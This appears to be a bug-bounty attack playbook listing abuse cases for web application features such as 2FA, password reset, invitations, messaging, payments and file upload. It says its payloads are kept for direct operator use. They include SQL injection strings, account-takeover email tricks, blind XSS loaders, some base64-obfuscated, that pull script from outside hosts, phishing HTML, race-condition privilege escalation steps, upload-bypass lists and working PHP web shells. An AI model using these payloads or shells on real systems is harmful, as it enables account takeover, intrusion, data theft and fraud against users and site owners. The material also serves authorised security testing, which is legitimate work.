# Feature & Functionality Abuse Reference

Per-feature attack playbook for application functionality: authentication flows (2FA, CAPTCHA, registration, reset/change email & password, logout), content features (ban, comments, contact, invites, messaging, newsletter, reviews, rich text, social sharing), and commerce features (money/refund/cart, file upload, name/phone change, billing, webhooks, API keys). Read this when you have an authenticated test account and want a checklist of abuse cases for a specific user-facing feature, or when mapping a feature's attack surface before staging targeted tests. Every payload, bypass string, and disclosed-report reference is preserved for direct operator use.

## Contents

- **Auth Flows** — 2FA/MFA, CAPTCHA bypass, registration, reset password, email change, password change, logout
- **Content Features** — ban, commenting, contact us, inviting, messaging, newsletter, review/rating, rich editor, social sharing
- **Commerce Features** — money/premium/refund/cart, file upload, change name, change phone, billing/shipping address, webhooks, API key management

---

# Auth Flows

## 2FA / MFA Abuse

### Setup-phase issues
- [ ] Secret not rotated after creation — old 2FA secret stays valid forever.
- [ ] QR code / secret still retrievable after activation (replay or in JS/source) — re-derive TOTP.
- [ ] Response manipulation during setup to mark 2FA verified (flip `status:false`→`true`, error→`200`).
- [ ] Old pre-2FA sessions not expired after enabling 2FA — hijacked session works without challenge.
- [ ] 2FA enabled without confirming email → account hijacking.
- [ ] IDOR: enable/disable 2FA on an arbitrary account via attacker-controlled user id.

### Bypass techniques
- [ ] Code reuse / not invalidated after first use (replay same OTP twice).
- [ ] No rate limit on verify endpoint → brute-force the 6-digit code (10^6 space at server speed).
- [ ] OTP/2FA code leaked in HTTP response body (capture in Burp, read response).
- [ ] Referrer header manipulation.
- [ ] Session-permission misconfig: pre-2FA session already has full privileges.
- [ ] 2FA mode switching (SMS → email) to a weaker/unprotected channel.
- [ ] OAuth callback path skips the 2FA step.
- [ ] Timeout/race condition on OTP validation.
- [ ] Cookie manipulation to assert authenticated state.
- [ ] Skip 2FA by directly navigating to a post-login URL.
- [ ] Default/guessable codes: `111111`, `123456`, `000000`; old OTP still valid.
- [ ] OTP brute via JSON array of all codes:
```json
{ "code": ["1000","1001","1002","1003","1004", "...", "9999"] }
```

### Disabling 2FA
- [ ] No rate limit on the disable endpoint.
- [ ] CSRF on disable functionality.
- [ ] Password-reset flow disables/bypasses 2FA.
- [ ] Logic bug in disable API.
- [ ] Backup-code abuse/extraction (dump via `/api/me` or similar); downgrade to no-rate-limit backup factor.

## CAPTCHA Bypass
- [ ] [Captcha bypass via response manipulation](https://bugcrowd.com/disclosures/55b40919-2c02-402c-a2cc-7184349926d7/login-capctha-bypass).
- [ ] **Do not send the captcha parameter** at all.
  - Switch POST→GET or other HTTP verbs.
  - Switch to/from JSON body.
- [ ] Send the captcha parameter **empty**.
- [ ] Check if the captcha value is in the page **source code**.
- [ ] Check if the value is inside a **cookie**.
- [ ] Try an **old captcha value**.
- [ ] Reuse the **same captcha value** multiple times with same or different sessionID.
- [ ] If captcha is a **math operation**, automate the calculation.
- [ ] If captcha is image-character based and only a few images are used, **detect by MD5**.
- [ ] OCR: `https://github.com/tesseract-ocr/tesseract`
- [ ] Online solver: Capsolver (`https://www.capsolver.com`).

## Registration Abuse

### Setup / tooling
- Throwaway email: protonmail, getairmail, temp-mail.org, mailinator.

### Username/email enumeration
- [ ] Find IDOR or endpoint in the registration process that leaks usernames/emails (non-bruteforce).

### SQLi in email field
```
{"email":"asd'a@a.com"}              --> Not Valid
{"email":"asd'or'1'='1@a.com"}       --> valid
{"email":"a'-IF(LENGTH(database())>9,SLEEP(7),0)or'1'='1@a.com"}  --> Delay 7,854ms
{"email":"\"a'-IF(LENGTH(database())=10,SLEEP(7),0)or'1'='1\"@a.com"} --> valid, Delay 8,696ms
{"email":"\"a"-IF(LENGTH(database())=11,SLEEP(7),0)or'1'='1\"@a.com"} --> valid, No delay
```
Ref: dimazarno "Bypassing email filter which leads to SQL injection".

### Email-verification bypass
- [ ] **Verify-bypass → PrivEsc** (Shopify): sign up free trial with attacker email, then change email to victim's; confirmation goes to OLD (attacker) inbox → claim victim email.
- [ ] **Verification link doesn't expire after email change → delete user account**: attacker saves unconfirmed signup link for `attacker@gmail.com`, gifts that Gmail to victim, later completes signup with saved link → overwrites victim's account; victim locked out.
- [ ] **Bypass via OAuth** ([H1 #1074047](https://hackerone.com/reports/1074047)): signup `victim@gmail.com` by email, then signup via Google login with same email → logged in.
- [ ] **Verification link leaked in response**: signup then read server response for the link.
- [ ] **Bypass via response manipulation** ([H1 #1406471](https://hackerone.com/reports/1406471)): enter wrong code, intercept, flip `{"status":false}`→`{"status":true}`.
- [ ] **Partner email confirmation bypass → store takeover** ([H1 #300305](https://hackerone.com/reports/300305)).
- [ ] **No rate limit on resend confirmation** ([H1 #774050](https://hackerone.com/reports/774050)) — replay 50+ times.
- [ ] **Broken-auth verify bypass**: signup email A → change to email B and verify → change back to A → A shows verified without ever clicking A's link.
- [ ] **ATO via email-parameter manipulation**:
```
# parameter pollution
email=victim@mail.com&email=hacker@mail.com
# array of emails
{"email":["victim@mail.com","hacker@mail.com"]}
# carbon copy
email=victim@mail.com%0A%0Dcc:hacker@mail.com
email=victim@mail.com%0A%0Dbcc:hacker@mail.com
# separators
email=victim@mail.com,hacker@mail.com
email=victim@mail.com%20hacker@mail.com
email=victim@mail.com|hacker@mail.com
# No domain / No TLD
email=victim
email=victim@xyz
# change param case
email=victim@mail.com&Email=attacker@mail.com
email@email.com,victim@hack.secry
email@email","victim@hack.secry
email@email.com:victim@hack.secry
email@email.com%0d%0avictim@hack.secry
%0d%0avictim@hack.secry
%0avictim@hack.secry
victim@hack.secry%0d%0a
victim@hack.secry%0a
victim@hack.secry%0d
victim@hack.secr%00
victim@hack.secry{{}}
```

### OTP bypass (registration)
- [ ] **Response manipulation**: capture success response (`status:1`), then on wrong-OTP request flip `status:0`→`status:1`.
- [ ] **Repeater swap**: register with non-existent phone, send to Repeater, change to your phone, get OTP, use it for the non-existent number.
- [ ] **No rate limit sending OTP**: brute OTP value in Repeater, wait for 200/302.
- [ ] **JSON OTP brute**: array of all codes (`"1000"…"9999"`).
- [ ] Default OTP `111111`/`123456`/`000000`; OTP leaked in response; old OTP still valid.

### Other registration bugs
- [ ] **Duplicate registration / overwrite existing user**: re-register same email different password; try case change (`abc@`→`Abc@`), `+1@`, trailing space, `%00`/`%09`/`%20`, `victim@gmail.com@attacker.com`, `victim@attacker.com@gmail.com`; then log in with the new password. ([H1 #187714](https://hackerone.com/reports/187714))
- [ ] **Delete any account (case-sensitivity DB conflict)**: confirm-email endpoint takes `userId=email` in URL — register a camel-case variant (`MAybeeEE@GmaiL.coM`) of an existing email; verification conflicts and breaks the original account.
- [ ] **DoS via long string** in name/password field → 500 ([H1 #738569](https://hackerone.com/reports/738569), [#223854](https://hackerone.com/reports/223854)).
- [ ] **PATH overwrite**: if profile is at `/{username}`, register reserved names `index.php`, `login.php`, `signup.php`, or `../../../../index.php` to hijack those pages.
- [ ] XSS/HTML injection in username/email.
- [ ] No rate limit in registration.
- [ ] Weak password policy: accepts `123456`, password == username/email.

## Reset Password Abuse
- [ ] [Weak cryptography in reset token → ATO](https://vasuyadav0786.medium.com/weak-cryptography-to-account-takeovers-87782224ed0d).
- [ ] **Host Header Poisoning** ([H1 #1108874](https://hackerone.com/reports/1108874), [normalization table](https://0xacb.com/normalization_table)): `victim.com@attacker.com` — redirect reset link to attacker host.
- [ ] **IDN homograph attack** → ATO.
- [ ] **Email-parameter manipulation (BAC)** — same pollution/array/CC/separator payload set as registration (above).
- [ ] **Token-swap mid-request**: forgot-password returns `{"email":"victim@gmail.com","token":"1234"}`; change to attacker email, forward; check whether old token is deactivated.
- [ ] **Response manipulation → ATO**: note successful response, request reset, enter `00000`, intercept response, delete error and set status 200 + success body.
- [ ] **IDOR on reset**: new-password request has no OTP field but carries a (leaked/encrypted) user id — swap it to change another account's password.
- [ ] **Race condition** ([PortSwigger lab](https://portswigger.net/web-security/race-conditions/lab-race-conditions-exploiting-time-sensitive-vulnerabilities)).
- [ ] **Play with the token**:
```
1- Completely remove the token
2- change it to 00000000...
3- use null/nil value
4- try expired token
5- try an array of old tokens
6- look for race conditions
7- change 1 char at begin/end to see if token is evaluated
8- use unicode char jutzu to spoof email address
```
- [ ] [Password reset broken logic (PortSwigger lab)](https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-broken-logic).
- [ ] No length check on password ([H1 #1411363](https://hackerone.com/reports/1411363)).
- [ ] XSS/HTML injection in email section.
- [ ] Brute-forcing reset tokens ([H1 #271533](https://hackerone.com/reports/271533)).
- [ ] No rate limit on reset ([H1 #1166066](https://hackerone.com/reports/1166066)).
- [ ] Username enumeration on reset page ([H1 #806151](https://hackerone.com/reports/806151)).
- [ ] **Token leaked via Referer header** ([H1 #1320242](https://hackerone.com/reports/1320242)): open reset link, don't change pw, click a 3rd-party link, check Referer for the token. Impact = CSRF-style pw change by whoever controls that site.
- [ ] Failure to invalidate session on reset ([H1 #411337](https://hackerone.com/reports/411337)).
- [ ] **HTML injection on reset page**: set name to `<h1>attacker</h1>` or `"abc><h1>attacker</h1>`; appears in reset email. Escalate with `<a href>` to phishing/fake reset page; chain stored XSS for cookie theft.
- [ ] Reset token sent over HTTP / cleartext session token transmission.
- [ ] Token not invalidated after use.
- [ ] Token not invalidated after email change / password change ([H1 #411337](https://hackerone.com/reports/411337)).
- [ ] Token has long expiry; not invalidated after new token requested; not invalidated after login.
- [ ] Password-policy restriction bypass ([H1 #1675730](https://hackerone.com/reports/1675730)).
- [ ] If reset-by-username exists: make two accounts, same username, different emails.
- [ ] **CRLF in URL**: `/resetPassword?0a%0dHost:attacker.tld` (also `x-host`, `true-client-ip`, `x-forwarded...`).

## Email Change Abuse
- [ ] **Domain-based authorization hijacking**: change email to attacker domain (get confirm link, DON'T verify) → change email to unregistered `victim@victimdomain.com` → click the earlier attacker link; if old link isn't revoked it verifies the victim domain email, granting domain-gated team/workspace/resource access.
- [ ] **Improper integrity → ATO** ([Akash Hamal](https://akashhamal0x01.medium.com/watch-out-the-links-account-takeover-32b9315390a7)): attacker links `attacker@website.com`, sends email-change confirmation link to victim; victim (logged in) clicks it → attacker email linked to victim account.
- [ ] **Insufficient session/token expiration** ([H1 #1006677](https://hackerone.com/reports/1006677)): previously issued email-change tokens don't expire when a new one is issued. Variant: user changes to `attacker@gmail.com`, then back to owned email and verifies — old attacker link still active → ATO via OAuth misconfig.
- [ ] **Misconfig between email-change and registration**: request change to `test@x.y` (get confirm link, don't confirm) → register a new account → then use the email-change confirmation link.
- [ ] **ATO by changing email to an existing account**: IDN homograph; bypass "email already exists" via NULL byte or trailing `%20` (`your@email.com%20`).
- [ ] XSS / HTML injection in email field (reflected in victim's email after changing to their address).
- [ ] **Lack of password confirmation on email change** → ATO ([H1 #292673](https://hackerone.com/reports/292673)).

## Password Change Abuse
- [ ] **Missing rate limit on current-password** ([H1 #1170522](https://hackerone.com/reports/1170522)): on `/change_password`, put wrong old password + valid matching new passwords, send to Intruder, brute `current_password` parameter.
- [ ] **Confirmed when not matching** ([H1 #803028](https://hackerone.com/reports/803028)): enter new password, leave confirmation blank, press enter → changes anyway.
- [ ] **CSRF** on change-password ([H1 #230436](https://hackerone.com/reports/230436)).
- [ ] **IDOR/misconfig → ATO**: change email to victim's, **remove header `X_auth_credentials` and param `currentPassword`**, set new password, send → 200 OK; login as victim. ([0x2m write-up](https://0x2m.medium.com/misconfiguration-in-change-password-functionality-leads-to-account-takeover-1314b5507abf))
- [ ] **Mass-assignment / old-pw bypass** ([rohitcoder](https://rohitcoder.medium.com/user-account-takeover-password-change-nice-catch-2293f4d272b2)): at `/users/[user_id]/edit`, intercept the profile-edit POST (`user[first_name]`, `user[last_name]`, ...) and bundle the password change to bypass the old-password requirement.
- [ ] **Abuse 2FA for persistence after pw change** ([Luke Berner](https://medium.com/@lukeberner/how-i-abused-2fa-to-maintain-persistence-after-a-password-change-google-microsoft-instagram-7e3f455b71a1)):
  - Attacker (Browser A): enter username + current password, stop at 2FA prompt, leave idle.
  - Victim (Browser B): change password and disable 2FA (should kill all sessions).
  - Attacker: optionally wait 20-30 min, refresh session via "Try another way" → re-select 2FA method.
  - Attacker: enter a valid 2FA code → if it logs in, you bypassed the pw reset + 2FA disablement.
- [ ] **Old session doesn't expire after pw change** ([H1 #1166076](https://hackerone.com/reports/1166076)): login in two browsers, change password in one, other stays logged in.
- [ ] Response manipulation.

## Logout Feature Abuse

### Server-side session invalidation (replay)
- [ ] **Active session replay**: capture a privileged request (e.g. `/api/v1/settings`) in Burp, log out, replay from Repeater — `200 OK` with data (instead of `401`) = session still alive server-side.
- [ ] **Token extraction from cookies**: copy session cookies (`session`, `JWT`, `auth_token`) before logout; log out; re-inject cookies and refresh — if logged back in, server didn't invalidate.
- [ ] **Concurrent session termination**: log in on Browser A + B; log out A; check whether B is also killed.
- [ ] **OAuth/OIDC token revocation**: confirm logout invalidates access/refresh tokens on the IdP backend, not just locally.

### CSRF on logout
- [ ] **Lack of CSRF token** on `GET /logout` or `POST /api/auth/logout` → forced-logout attack.
- [ ] **GET method**: if logout works via GET, `<img src="https://target.com/logout">` logs out any visitor.
- [ ] **Token omission/alteration**: remove or randomize the CSRF token in the logout POST; if it still logs you out, validation is broken.
- [ ] **SameSite laxity**: session cookies marked `SameSite=None` enable cross-site forced-logout (want `Strict`/`Lax`).

### Browser cache
- [ ] **Back-button exposure**: after logout, hit Back — sensitive cached pages readable without re-auth = cache-control failure.

---

# Content Features

## Ban Feature Abuse

Test that a ban actually severs all interaction paths, both inbound (others → banned user) and outbound (banned user → app), plus unauth recovery flows and data leakage.

### Inbound Interactions (Active User → Banned User)
- [ ] **Collaboration Test:** can an active user invite/assign/add the banned user's email/ID to a private project, team, or workspace? (Ref: banned user still invitable as collaborator + able to reset password — HackerOne #1959219)
- [ ] **Asset Transfer Test:** can an active user transfer ownership of a resource (repo, billing account, funds) to the banned user?
- [ ] **Mention/Ping Test:** can an active user @mention or DM the banned user, and does the system process it and email-notify them?

### Outbound Interactions (Banned User → Application)
- [ ] **Stale Session Test:** ban an account that has an active session in another browser — does that session die immediately, or can the old session cookie still navigate / make API calls?
- [ ] **API Token Test:** are PATs / API keys revoked on ban? Try fetching/modifying data with an old API token.
- [ ] **OAuth / SSO Test:** if banned user logs in via Google / corporate SSO, can they still auth into peripheral services, support portals, or subdomains?

### Unauthenticated Feature Access
- [ ] **Password Reset Test:** can the banned user request a reset, receive the email, and change their password (restoring access)?
- [ ] **Email Verification Test:** does re-verifying email or clicking an old "Confirm Email" link restore account state?
- [ ] **Support Portal Test:** can the banned user create tickets / interact with Zendesk/Helpdesk integration via their banned email?

### Data Privacy & Leakage
- [ ] **Profile IDOR Test:** frontend may 404 the banned profile, but does the API (e.g. `/api/v1/users/{banned_id}`) still leak their PII?
- [ ] **Webhook/Integration Test:** are the banned user's previously-configured webhooks / Slack / Discord integrations still firing and exfiltrating company data to their external servers?

## Commenting

### IDOR — post comments impersonating other users
- [ ] Change the request email to a registered email on the target.
- [ ] Change email to an unregistered email, then register with it.
- [ ] Change the ID by one (or swap the whole id for another user's ID).

### IDOR — read other users' comments
1. Find fields/forms where you shouldn't see others' comments.
2. Analyze the traffic.
3. Change the identifier to user B → read user B's comments.

### DOM Clobbering
Inject elements whose `id` shadows native DOM methods so JS references return an empty object:
```html
<img id="getElementById">
<img id="querySelector">
<img id="getElementByTagName">
```
Result: `Uncaught TypeError: document.getElementById is not a function`.

Via a BBCode image tag (clobber smuggled into allowed `[img]` markup):
```text
[img width="100" id="getElementById" height="50"]https://www.bbcode.org/images/lubeck_small.jpg[/img]
```
Renders an `<img>` with the clobbering `id`, breaking page functionality (can hang the browser).

### Markup-language data exfil (tracking pixel)
If the comment box supports markup/images, embed an invisible tracking image:
```text
Go to https://iplogger.org/
choose "invisible image"
send the comment
```
(See "A picture that steals Data" technique.)

### Thread / posting checklist
- [ ] Unlimited comments on a thread (no cap).
- [ ] Single-comment restriction → try **race condition** to post multiple.
- [ ] "Comment as verified/privileged user" option → tamper params to gain that flag.
- [ ] Post comments impersonating other users.

## Contact Us

- [ ] **No rate limit** on contact-us endpoints (HackerOne #856305).
- [ ] **Blind XSS** on image-upload support chat (HackerOne #1010466).
- [ ] **Attachments links accessible after form submission** (unauth access to uploaded files).

### Blind XSS payloads
```html
"><img src=x id=dmFyIGE9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgic2NyaXB0Iik7YS5zcmM9Ii8veHNzLnJlcG9ydC9zL000U1pUOCI7ZG9jdW1lbnQuYm9keS5hcHBlbmRDaGlsZChhKTs&#61; onerror=eval(atob(this.id))>
'"><script src=//xss.report/s/M8SZT8></script>
"><script src="https://js.rip/l5j9hbki0b"></script>
"><img src=x id=dmFyIGE9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgic2NyaXB0Iik7YS5zcmM9Imh0dHBzOi8vanMucmlwL2w1ajloYmtpMGIiO2RvY3VtZW50LmJvZHkuYXBwZW5kQ2hpbGQoYSk7 onerror=eval(atob(this.id))>
```
(The base64 in `id` decodes to a `document.createElement("script")` loader; `onerror=eval(atob(this.id))` executes it — evades naive `<script>` filtering.)

### HTML injection
```html
Https://evil.comxxxxxxxxxxxxxxxxxxxxeeeeeeeeeeaaaaaaaaaaaaa%20%22<b>hello</b><h1>hacker</h1><a Href='abc.com'>xxxx</a>abc.comxxxxxxxxxxxxxxxxxxxxeeeeeeeeeeaaaaaaaaaaaaacxcccc
```

### Img injection
```html
"/><img src="x"><a href="https://evil.com">login</a>
```

## Inviting Feature

### Token issues
- [ ] **Token leaked in response** of the `Resend-Token` endpoint.
- [ ] **Failure to invalidate token** (invite link never expires):
  1. Generate invite link, send to secondary account.
  2. Accept the invitation.
  3. Remove the secondary user from the team.
  4. Rejoin the org using the **same** invite link → still works.

### Privilege / access-control flaws
- [ ] **Second admin can deactivate 2FA for first admin without password:** admin normally needs a password to disable 2FA, but an invited second admin can disable the first admin's 2FA with no password.
- [ ] **IDOR in email param on invite signup:** admin invites a specific email; user opens the email and intercepts the registration submit; change the `email` parameter → email is swapped successfully.
- [ ] **API misconfig → privesc:** login request contains `role:"user"`; match-and-replace to `role:"admin"`. Login logs you out, but the API endpoints now return all admin info in Burp.
- [ ] **Signup without accepting invitation:** send invite to `test@example.com`; disregard the invite and sign up directly; the email becomes part of the org. Org dashboard still shows the invite as "not accepted", yet the user is silently a member.
- [ ] **Logic error → project takeover:** attacker invited as member changes their display name to bad chars (HTML tags, `%00`, Latin look-alikes); victim's "remove from team" request errors out and never executes → attacker can't be removed.
- [ ] **XSS in first-name** through the invitation link.

### BAC matrix (auth-analyzer method)
Methodology: feed the low-priv user's JWT + cookie to Auth Analyzer; it replays all admin requests as the low-priv user.
- [ ] Member invite admin
- [ ] Viewer edit content
- [ ] Member invite member
- [ ] Member edit org settings
- [ ] Member can remove members
- [ ] Viewer can edit
- [ ] Member edit permissions

### Race conditions
- [ ] Race condition in invite user
- [ ] Race condition in accepting invitation

**Race → Role Escalation (Viewer → Admin):**
- [ ] Log in as **Admin**; capture `POST /api/brands/users/invite/`.
- [ ] Duplicate into 2 Burp Repeater tabs.
- [ ] Request A: `role: viewer`; Request B: `role: admin`.
- [ ] Send both as **single-packet concurrent** ("Send group in parallel").
- [ ] Confirm **2 separate invite links** in the target inbox.
- [ ] Accept the Viewer invite (account locked as Viewer); then open the Admin invite link → account is now Admin despite "immutable" role.

**Bonus — Ghost Admin (UI=Viewer, backend=Admin):**
- [ ] Generate both links via the race; accept the **Admin** invite first, then the **Viewer** invite.
- [ ] UI shows Viewer; perform an Admin-only action via API → succeeds. Document the mismatch.

### U+3164 Hangul Filler abuse
**Part 1 — Duplicate invitation bypass:**
- [ ] As Admin, invite `victim@target.com` (works once).
- [ ] Intercept a second invite; append Hangul Filler `U+3164` after the email → `"victim@target.com ㅤ"`.
- [ ] Response is **`201 Created`** instead of "already invited"; two invite emails arrive.

**Part 2 — Permanent account lockout (DoS):**
- [ ] As Admin send poisoned invite `victim@target.comㅤ` (U+3164 appended).
- [ ] Victim clicks the poisoned link and completes registration (looks normal).
- [ ] Victim tries to log in with the clean `victim@target.com` → **auth fails** (backend can't find the dirty email).
- [ ] Admin dashboard shows the malformed email identically (invisible char) → victim permanently locked out.

**Inject U+3164 in Burp:** switch to Hex view, find end of email value, insert bytes `E3 85 A4` (UTF-8 of U+3164), or paste `ㅤ` directly into the raw body.

## Messaging Features

### Injection / XSS
- [ ] Blind XSS / HTML injection.
- [ ] HTML injection in email rendering / email notification section.
- [ ] Inject in message **body**, **subject/title**, and **reply** field.
- [ ] Email header injection (`\n`, `%0a`).

Payloads:
```html
tester'\"/><<h1>h1>ester0x88<</h1>/h1>
0x88"><<img/src=https://tinyurl.com/ynaeed3d>img/src=https://tinyurl.com/ynaeed3d>
Your Account has been suspended you should change your password From Here <a/href=https://evil.com>change password</a
```
Verify execution both in the **web UI** and in **email notifications**.

### Markup-language data exfil
- [ ] If markup/images supported, embed an invisible tracking image (iplogger.org) to exfil viewer data.

### IDOR / access control
- [ ] Access other users' messages by manipulating message ID, conversation/thread ID, user ID, or recipient param.
- [ ] Privilege escalation: read restricted/deleted/archived threads, cross-role viewing (client ↔ staff) via direct endpoints.

### Session management
- [ ] Messages must be inaccessible after logout; old session tokens must not be reusable.

### File upload
- [ ] Upload dangerous types (HTML, SVG, JS, PDF with embedded scripts).
- [ ] Double-extension / Content-Type bypass.
- [ ] Direct URL access to attachments (unauth).

### API / data exposure
- [ ] Inspect API responses for leaked emails, internal IDs, stack traces, message metadata across accounts.
- [ ] Unauthenticated endpoint access.

### Rate limiting / DoS
- [ ] Message spam, notification flooding, very long messages (10k+ chars).
- [ ] Race conditions.

### Business logic / misc
- [ ] Message replay prevention, modification restrictions, enforcement of messaging policies/restrictions.
- [ ] CSRF PoC on send-message.
- [ ] Input validation: Unicode, emojis, null bytes.

## Newsletter

- [ ] **IDOR:** change the newsletter ID.
- [ ] **Excessive data exposure:** server may leak a lot of info in the response.
- [ ] **CSRF:** on subscribe / unsubscribe.

### Injection
- [ ] SQL injection in `email` or other parameters.
- [ ] XSS / HTML injection:
```text
https://testbuguser.myshopify.com/?contact[email]%20onfocus%3djavascript:alert(%27xss%27)%20autofocus%20a=a&form_type[a]aaa
```

### Unverified user can post newsletter (HackerOne #1691603)
1. Sign up (don't verify email).
2. Jump directly to the article/newsletter URL (e.g. `https://www.linkedin.com/post/new/`) — newsletter option absent.
3. From a verified account, create a newsletter and capture the request.
4. Replay that request with the **unverified** user's cookies → newsletter created.

### BAC — fill form with someone else's email (HackerOne #145396)
An unsubscribe form, when fed other users' emails, unsubscribes them; it also returns a "not subscribed" message → acts as a **subscription-status oracle** for arbitrary emails.

### No rate limit → email spam (HackerOne #145612)
- [ ] Missing captcha / empty verification code (e.g. phpList) lets attackers send unlimited spam from the target's mail infra; no send limit observed.

### Host header injection / redirection via signup (HackerOne #229498)
- [ ] The `referrer` attribute on "Join our email list" signup boxes is host-header-injectable. Setting it to an outside domain makes all links in the welcome email (e.g. "Welcome to Starbucks") redirect through the attacker's domain.

## Review / Rating

- [ ] **Verified-reviewer spoof:** post a review marked "Verified" **without purchasing** the product.
- [ ] **Rating out of range:** if scale is 1–5, submit `0`, `6`, or a negative value.
- [ ] **Multiple ratings per user** on one product → strong **race condition** target.
- [ ] **File upload field:** check whether any extension is accepted (protections often missing here).
- [ ] **Post reviews as other users.**
- [ ] **CSRF:** review submission is often not token-protected.

### Rating/quote feature abuse — client-trusted price (mass assignment)
A driver-insurance site calculated the yearly rate client-side and submitted it; tampering `yearly_rate` lowered the cost of the signed offer:
```http
POST /prepare_offer HTTP/1.1
Host: vulnlab.com
Content-Type: application/json

{'customer_name': 'John Doe', 'yearly_rate': '3644', 'is_young': false}
```
Lower `yearly_rate` → pay less for the same service, accepted as a signed offer. (Generalize: any feature that submits a server-computed value back from the client is a tampering candidate.)

## Rich Editor / Text

- [ ] First, exercise all built-in functions (bold, links, embedded images) — then attack the sanitizer.
- [ ] **XSS bypass payloads for rich-text editors:**
```html
<</p>iframe src=javascript:alert()//
<a href="aaa:bbb">x</a>
<a href="j%26Tab%3bavascript%26colon%3ba%26Tab%3blert()">x</a>
```
- [ ] **Hyperlink injection** (markdown link with attacker URL):
```text
[Click on me to claim 100$ vouchers](https://evil.com)
```

## Social Sharing

### Parameter pollution → reflected attacker URL in share links (HackerOne #105953)
1. Find an article/blog with social-share buttons (Facebook, Twitter, etc.), e.g. `https://target.com/how-to-hunt`.
2. Append a polluting payload:
```text
https://target.com/how-to-hunt?&u=https://attacker.com/vaya&text=another_site:https://attacker.com/vaya
```
3. Load the URL, click "share to social media", and observe whether the shared content includes `https://attacker.com` → vulnerable if the attacker URL is reflected into the share payload.

---

# Commerce Features

## Money-Related Features

### Premium Feature Abuse
- [ ] Forcefully browse areas/endpoints reserved for premium accounts.
- [ ] Pay for a premium feature, then cancel/refund — if feature stays usable after refund = monetary impact.
- [ ] Apps often gate premium via true/false request or response values. Use **Burp Match & Replace** to flip them while browsing and unlock premium.
- [ ] Check **cookies / localStorage** for a variable that decides premium access — tamper it.

### Refund Feature Abuse
- [ ] Buy a product (often a subscription), request a refund, check if the feature is still accessible.
- [ ] Try **currency arbitrage** (pay in one currency, refund in another).
- [ ] Send multiple subscription-cancellation requests (race condition) to get multiple refunds.

### Cart / Wishlist Abuse
- [ ] Add a product in **negative quantity** alongside positive-quantity products to balance/lower the total.
- [ ] Add a product in more than the available quantity.
- [ ] When moving a wishlist item to cart, test moving it into **another user's cart** or deleting from theirs (cross-user).

### IDOR in Order Number
```
https://example.com/account/orders/12345
GET /account.php?history=y&orderno=10425128 HTTP/2
https://example.com/pdf/><ordernumber>.pdf
https://example.com/pdf/10425128.pdf
```

### Leaking Credit Card Details in Responses
- App view shows only last 4 digits, but raw JSON response may over-return full PAN, CVV, expiry. Always inspect the raw response.
```json
HTTP/1.1 200 OK
{"first_name":"Harry","last_name":"Potter","isAdmin":false,"location":"London",
 "last_bill_cycle":"110219","mask_cc":"******4510","exp_date":"08/23",
 "cvv":"123","full_card":"6011111111114510"}
```

### Guest-Order → Order History / PII Leak (account pre-takeover)
Preconditions: app allows **guest checkout** without an account AND signup has **no email verification** (or a verification bypass).
1. Place a guest order using the victim's email (`victim@example.com`).
2. Victim receives the receipt email.
3. Attacker registers an account with `victim@example.com` (no verification).
4. Open order-history page → previously made guest orders appear → Order History + PII leak.

### Bypass Transfer-Money Limit (negative number)
Server-side check only blocks amounts `> 3000`; negatives slip through and are later normalized to positive.
```http
PUT /v1/api/transfer-money HTTP/1.1
Content-Type: application/json

{'csrf_token':'...','amount':'-4500','currency':'USD','customer_account':'012-90829-012'}
```
Response: `HTTP/1.1 200 OK`. Negative value bypasses the "greater than" logic while still processing.

### Borrow Money Without Return (invalid date)
- [ ] Set the loan return/first-payment date to a non-existent day like `31/February` so the repayment date never arrives.
```http
PUT /v1/api/customer/loan HTTP/1.1
Content-Type: application/json

{'csrf_token':'...','loadId':'PID6459','first_payment':'31022015'}
```
(February has only 28/29 days → `31022015` never comes due.)

### Discount / Gift / Coupon Flaws
- [ ] Apply the **same code more than once** (reusable coupon).
- [ ] Input gift code, intercept, then **remove it from the request**.
- [ ] **Manipulate the response** when reusing a discount code.
- [ ] Discount covers multiple items? Collect items, intercept, change to one item.
- [ ] **No rate limit** → HackerOne #123091.
- [ ] **Race condition** → HackerOne #157996, #759247. Send the redeem request many times asynchronously to redeem one code/gift card multiple times = free money.
- [ ] Race conditions to **bypass invitation limit** → HackerOne #115007.
- [ ] **Mass Assignment / HTTP Parameter Pollution** to add multiple coupon codes when UI accepts only one.
- [ ] Test **XSS / SQLi** (missing input sanitization) on the coupon field.
- [ ] Add discount codes to products **not covered** by the discount by tampering server-side.

Race-condition PoC:
```
- Account → 'Promo Codes' → redeem promo code (e.g. 'dallas20').
- Intercept, replay the request multiple times asynchronously.
- Code is redeemed multiple times.
```

### Buy Products at Lower Price (payment-data replay)
1. Add cheap items to cart.
2. During payment, capture the encrypted payment data sent to the gateway.
3. Start a new session, add expensive/many items.
4. Replace payment data with the captured cheap data.
5. If app doesn't cross-validate, you buy at the lower price.

### IDOR in Change Price
1. Make a buy request.
2. Change the price in the request/response.

### Currency Arbitrage
1. Pay in one currency (e.g. USD), request refund in another (e.g. EUR).
2. Conversion-rate difference can yield more money.
3. Change USD to a weaker currency for gain.

### Delivery Charges Abuse
- [ ] Tamper delivery charge to a **negative value** to reduce the final total.
- [ ] Tamper params to force **free delivery**.

## File Upload

### Extension Fuzzing / Bypass
Blacklisted-extension alternatives:
```
PHP: .phtm .phtml .phps .pht .php2 .php3 .php4 .php5 .shtml .phar .pgif .inc
ASP: .asp .aspx .cer .asa
JSP: .jsp .jspx .jsw .jsv .jspf
ColdFusion: .cfm .cfml .cfc .dbm
Random caps: .pHp .pHP5 .PhAr
pht phpt phtml php3 php4 php5 php6 php7 phar pgif phtm phps shtml inc
```
Whitelist bypasses:
```
file.jpg.php
file.php.jpg
file.php.blah123jpg
file.php%00.jpg
file.php\x00.jpg
file.php%00
file.php%20
file.php%0d%0a.jpg
file.php.....
file.php/
file.php.\
file.
.html
```
- [ ] Upload `asp` payload using `.cer` & `.asa` extensions (IIS / Windows).
- [ ] Upload `.eml` file when `Content-Type: text/html`.

### Web Shell Payloads (PHP)
```php
<?php system($_GET["cmd"]);?>        # ?cmd=ls -la
<?=`$_GET[0]`?>                      # ?0=command
<?=`$_POST[0]`?>                     # curl -X POST .../shell.php -d "0=command"
<?=`{$_REQUEST['_']}`?>              # ?_=command  OR  -d "_=command"
<?=$_="";$_="'";$_=($_^chr(4*4*(5+5)-40)).($_^chr(47+ord(1==1))).($_^chr(ord('_')+3)).($_^chr(((10*10)+(5*3))));$_=${$_}['_'^'o'];echo`$_`?>
# ?0=command
